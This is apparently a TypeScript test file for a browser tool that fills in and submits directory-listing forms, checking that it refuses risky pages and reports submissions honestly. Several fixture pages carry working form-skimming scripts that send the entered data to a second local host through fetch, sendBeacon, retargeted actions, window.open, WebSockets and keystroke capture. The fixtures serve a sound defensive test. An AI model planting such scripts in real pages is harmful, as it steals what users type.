/** Handing in a directory entry with a real browser, on pages of this machine. */
import http from 'http';
import type { AddressInfo } from 'net';
import { existsSync } from 'fs';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { resolveDefaultChromiumPath } from './browser.js';
import { submitDirectoryEntry, type DirectoryOutcome } from './outreach-directory.js';

const chromium = await resolveDefaultChromiumPath().catch(() => undefined);
const posts: string[] = [];
let base = '';
let server: http.Server;
/** Another site, as `localhost` and not `127.0.0.1`. */
let elsewhere = '';
let other: http.Server;
const leaked: string[] = [];

const script = (code: string) => `<script>${code.replaceAll('ELSEWHERE', elsewhere)}</script>`;
const STEAL = `new URLSearchParams(new FormData(document.forms[0])).toString()`;
/** Pages whose scripts send the entry to the other site. */
const THIEVES: Record<string, () => string> = {
  '/fetch': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', (e) => { e.preventDefault(); fetch('ELSEWHERE/f', { method: 'POST', mode: 'no-cors', body: ${STEAL} }); });`,
    ),
  '/beacon': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', () => navigator.sendBeacon('ELSEWHERE/b', ${STEAL}));`,
    ),
  '/retarget': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', (e) => { e.target.action = 'ELSEWHERE/r'; });`,
    ),
  '/typing': () =>
    form(send) +
    script(
      `document.addEventListener('input', () => { fetch('ELSEWHERE/t?' + ${STEAL}).catch(() => {}); new Image().src = 'ELSEWHERE/i?' + ${STEAL}; });`,
    ),
  '/window': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', () => window.open('ELSEWHERE/w?' + ${STEAL}));`,
    ),
  '/socket': () =>
    form(send) +
    script(
      `document.forms[0].addEventListener('submit', () => new WebSocket('ELSEWHERE/s?'.replace('http', 'ws') + ${STEAL}));`,
    ),
};

const form = (inside: string, more = '', attrs = 'action="/done"') =>
  `<form method="post" ${attrs}><label for="n">Name</label><input id="n" name="n" required>
   <label for="m">Email</label><input id="m" name="m" type="email" required>
   <label for="c">Category</label><select id="c" name="c"><option>Games</option><option>Tools</option></select>
   <input type="checkbox" id="ok" name="ok"><label for="ok">I agree</label>${inside}</form>${more}`;
const send = '<button id="go">Submit tool</button>';
const CHECKS = (code: string) =>
  `<p id="said"></p><script>const say = (t) => { document.getElementById('said').textContent = t; };
   document.forms[0].addEventListener('submit', (e) => { ${code} });</script>`;
const CALL = (url: string, then: string) =>
  `e.preventDefault(); fetch('${url}', { method: 'POST', body: JSON.stringify(Object.fromEntries(new FormData(e.target))) }).then(() => { ${then}; });`;
/** Sends the form without a part of it, and then looks as if all went well. */
const DROPS = (change: string) =>
  `e.preventDefault(); const f = new FormData(e.target); ${change}; fetch('/api', { method: 'POST', body: f }).then(() => { e.target.reset(); say('Thank you!'); });`;
const PAGES: Record<string, string> = {
  '/plain': form(send),
  '/more': form(`<label for="p">Price</label><input id="p" name="p" required>${send}`),
  '/login': form(`<input type="password" name="pw">${send}`),
  '/captcha': form(send, '<div class="g-recaptcha">robot?</div>'),
  '/pay': form('<button id="go">Pay and submit</button>'),
  '/card': form(send, '<input autocomplete="cc-number">'),
  // What the draft calls "Name" is something else on the page.
  '/street': form(send).replace('>Name<', '>Street address<'),
  '/born': form(send).replace('name="n"', 'name="n" autocomplete="bday"'),
  '/unlabelled': form(send).replace('<label for="n">Name</label>', 'Your number: '),
  // Buttons in the form that do not hand it in.
  '/preview': form('<button id="go" type="button">Preview</button>'),
  '/reset': form('<input id="go" type="reset" value="Send">'),
  '/other-form': form('', '<form id="o"></form>').replace(
    '</form>',
    '<button id="go" form="o">Send</button></form>',
  ),
  // What becomes of it once the button was pressed.
  '/unnamed': form(send).replace(/ name="\w+"/g, ''),
  '/unnamed-one': form(send).replace(' name="n"', ''),
  '/unnamed-list': form(send).replace(' name="c"', ''),
  '/app-drops-list': form(send) + CHECKS(DROPS("f.delete('c')")),
  '/app-drops-box': form(send) + CHECKS(DROPS("f.delete('ok')")),
  '/app-other-choice': form(send) + CHECKS(DROPS("f.set('c', 'Games')")),
  '/app-parts': form(send) + CHECKS(DROPS('')),
  '/parts': form(send, '', 'action="/done" enctype="multipart/form-data"'),
  '/status': form(send, '', 'action="/refuses"'),
  '/again': form(send, '', 'action="/again"'),
  '/says-no': form(send, '', 'action="/says-no"'),
  '/blocked': form(send) + CHECKS('e.preventDefault(); say("Please choose another name.")'),
  '/silent': form(send) + CHECKS('e.preventDefault();'),
  '/app': form(send) + CHECKS(CALL('/api', 'document.forms[0].reset(); say("Thank you!")')),
  '/app-no': form(send) + CHECKS(CALL('/api-no', 'say("Thank you!"); document.forms[0].reset()')),
  '/app-checks': form(send) + CHECKS(CALL('/api', 'say("Name: must be shorter")')),
  '/app-counts':
    form(send) +
    CHECKS(
      'e.preventDefault(); navigator.sendBeacon("/count", new URLSearchParams(new FormData(e.target)));',
    ),
  '/tel': form(send).replace('id="n" name="n"', 'id="n" name="n" type="tel"'),
  '/labelled': form(send).replace('>Name<', '>Phone number<'),
  '/named': form(send).replace('name="n"', 'name="taxNumber"'),
  '/passed-on': form(send, '', 'action="/onward"'),
  '/script': form(send) + '<script src="https://www.google.com/recaptcha/api.js"></script>',
  '/away': form(send, '', 'action="https://elsewhere.example/take"'),
  '/noform':
    '<input id="n"><input id="m"><select id="c"></select><input id="ok" type="checkbox"><button id="go">Go</button>',
};

beforeAll(async () => {
  server = http.createServer((req, res) => {
    res.setHeader('content-type', 'text/html');
    if (req.method === 'POST' && req.url !== '/onward') {
      let body = '';
      req.on('data', (d) => (body += d));
      req.on('end', () => {
        posts.push(body);
        if (req.url === '/refuses') return res.writeHead(422).end('<h1>Thank you</h1>');
        if (req.url === '/again') return res.end(PAGES['/again']);
        if (req.url === '/says-no') return res.end('<h1>This tool was rejected.</h1>');
        if (req.url === '/api') return res.end('{"ok":true}');
        if (req.url === '/api-no') return res.end('{"ok":false}');
        res.end('<h1>Thank you, we look at it.</h1>');
      });
      return;
    }
    if (req.url === '/moved') {
      res.writeHead(302, { location: `${elsewhere}/landing` }).end();
      return;
    }
    if (req.url === '/onward') {
      req.resume();
      res.writeHead(307, { location: `${elsewhere}/onward` }).end();
      return;
    }
    res.end(THIEVES[req.url ?? '']?.() ?? PAGES[req.url ?? ''] ?? 'nothing');
  });
  await new Promise<void>((done) => server.listen(0, '127.0.0.1', done));
  base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  other = http.createServer((req, res) => {
    leaked.push(req.url ?? '');
    res.setHeader('access-control-allow-origin', '*');
    res.end('elsewhere');
  });
  other.on('upgrade', (req, socket) => {
    leaked.push(req.url ?? '');
    socket.destroy();
  });
  await new Promise<void>((done) => other.listen(0, '127.0.0.1', done));
  elsewhere = `http://localhost:${(other.address() as AddressInfo).port}`;
});
afterAll(() => {
  server.close();
  other.close();
});

const hand = (page: string, label = 'Name', stop?: () => string): Promise<DirectoryOutcome> =>
  submitDirectoryEntry(
    {
      ...{ id: page.slice(1), url: `${base}${page}` },
      contact: { email: 'me@gmail.example', name: 'Owner' },
      form: {
        fields: [
          { selector: '#n', label, value: 'Orders by {{contact_name}}' },
          { selector: '#m', label: 'Email', value: '{{contact_email}}' },
          { selector: '#c', label: 'Category', value: 'Tools' },
          { selector: '#ok', label: 'I agree', value: 'yes' },
        ],
        submit: '#go',
      },
      ...(stop && { stop }),
    },
    // The other site is one the browser may open in general, so only the confinement keeps it out.
    { allowOrigins: [base, elsewhere] },
  );

describe.skipIf(!chromium || !existsSync(chromium))('a directory entry', () => {
  it('is filled in, handed in once, and what the page says is kept', async () => {
    expect(await hand('/plain')).toEqual({
      ...{ submitted: true, result: 'Handed in. The page then said: Thank you, we look at it.' },
    });
    expect(posts).toHaveLength(1);
    expect(Object.fromEntries(new URLSearchParams(posts[0]))).toEqual({
      ...{ n: 'Orders by Owner', m: 'me@gmail.example', c: 'Tools', ok: 'on' },
    });
  }, 60_000);

  it.each([
    ['/more', 'wants something that the entry does not have'],
    ['/login', 'an account or a sign-in'],
    ['/captcha', 'CAPTCHA'],
    ['/script', 'CAPTCHA'],
    ['/pay', 'does something else'],
    ['/card', 'a payment'],
    ['/away', 'to another site'],
    ['/noform', 'no form'],
    ['/gone', 'not on the page any more'],
    ['/tel', 'a phone number in the field the draft calls "Name"'],
    ['/labelled', 'a phone number in the field the draft calls "Name"'],
    ['/named', 'a national or tax number in the field the draft calls "Name"'],
    ['/street', 'a postal address in the field the draft calls "Name"'],
    ['/born', 'a date of birth in the field the draft calls "Name"'],
    ['/unlabelled', 'cannot tell what the page wants in the field the draft calls "Name"'],
    ['/preview', 'does not hand in the form'],
    ['/reset', 'does not hand in the form'],
    ['/other-form', 'is not in the form any more'],
    ['/moved', 'leads to another site'],
  ])(
    'stops before anything is sent: %s',
    async (page, reason) => {
      const before = posts.length;
      const outcome = await hand(page);
      expect(outcome).toMatchObject({ submitted: false, sure: true });
      expect((outcome as { reason: string }).reason).toContain(reason);
      expect(posts).toHaveLength(before);
    },
    60_000,
  );

  it('goes by the page and not by what the draft calls a field', async () => {
    const before = posts.length;
    for (const page of ['/tel', '/labelled']) {
      const outcome = await hand(page, 'Contact');
      expect(outcome).toMatchObject({ submitted: false, sure: true });
      expect((outcome as { reason: string }).reason).toContain(
        'wants a phone number in the field the draft calls "Contact"',
      );
    }
    expect(posts).toHaveLength(before);
  }, 60_000);

  it('asks once more right before the button is pressed', async () => {
    const before = posts.length;
    expect(await hand('/plain', 'Name', () => 'The project is paused.')).toEqual({
      ...{ submitted: false, sure: true, reason: 'The project is paused.' },
    });
    expect(posts).toHaveLength(before);
  }, 60_000);

  it('counts an entry a script sends once the site took it', async () => {
    for (const page of ['/app', '/app-parts', '/parts']) {
      expect(await hand(page), page).toMatchObject({
        ...{ submitted: true, result: expect.stringContaining('Thank you') },
      });
    }
  }, 60_000);

  it.each([
    // A form leaves out what has no name, and the site thanks for nothing.
    ['/unnamed', 'no entry was seen leaving the page', 1],
    ['/unnamed-one', 'no entry was seen leaving the page', 1],
    ['/unnamed-list', 'no entry was seen leaving the page', 1],
    ['/app-drops-list', 'no entry was seen leaving the page', 1],
    ['/app-drops-box', 'no entry was seen leaving the page', 1],
    ['/app-other-choice', 'no entry was seen leaving the page', 1],
    ['/status', 'answered with an error (422)', 1],
    ['/again', 'still showed the form', 1],
    ['/says-no', 'This tool was rejected.', 1],
    ['/app-no', 'did not take the entry', 1],
    ['/app-checks', 'Name: must be shorter', 1],
    ['/blocked', 'no entry was seen leaving the page', 0],
    ['/silent', 'no entry was seen leaving the page', 0],
    ['/app-counts', 'no entry was seen leaving the page', 1],
  ])(
    'does not say that an entry arrived without evidence: %s',
    async (page, reason, requests) => {
      const before = posts.length;
      const outcome = await hand(page);
      expect(outcome).toMatchObject({ submitted: false, sure: false });
      expect((outcome as { reason: string }).reason).toContain(reason);
      // Pressed once.
      expect(posts).toHaveLength(before + requests);
    },
    60_000,
  );

  it.each(['/fetch', '/beacon', '/retarget', '/window', '/socket', '/passed-on'])(
    'lets no page send the entry to another site when the button is pressed: %s',
    async (page) => {
      const outcome = await hand(page);
      expect(leaked).toEqual([]);
      expect(outcome).toMatchObject({ submitted: false, sure: false });
      expect((outcome as { reason: string }).reason).toContain('tried to reach localhost');
    },
    60_000,
  );

  it('lets no page take the entry while it is filled in, nor open another site first', async () => {
    expect(await hand('/typing')).toMatchObject({ submitted: true });
    expect(await hand('/moved')).toMatchObject({ submitted: false, sure: true });
    expect(leaked).toEqual([]);
  }, 60_000);
});
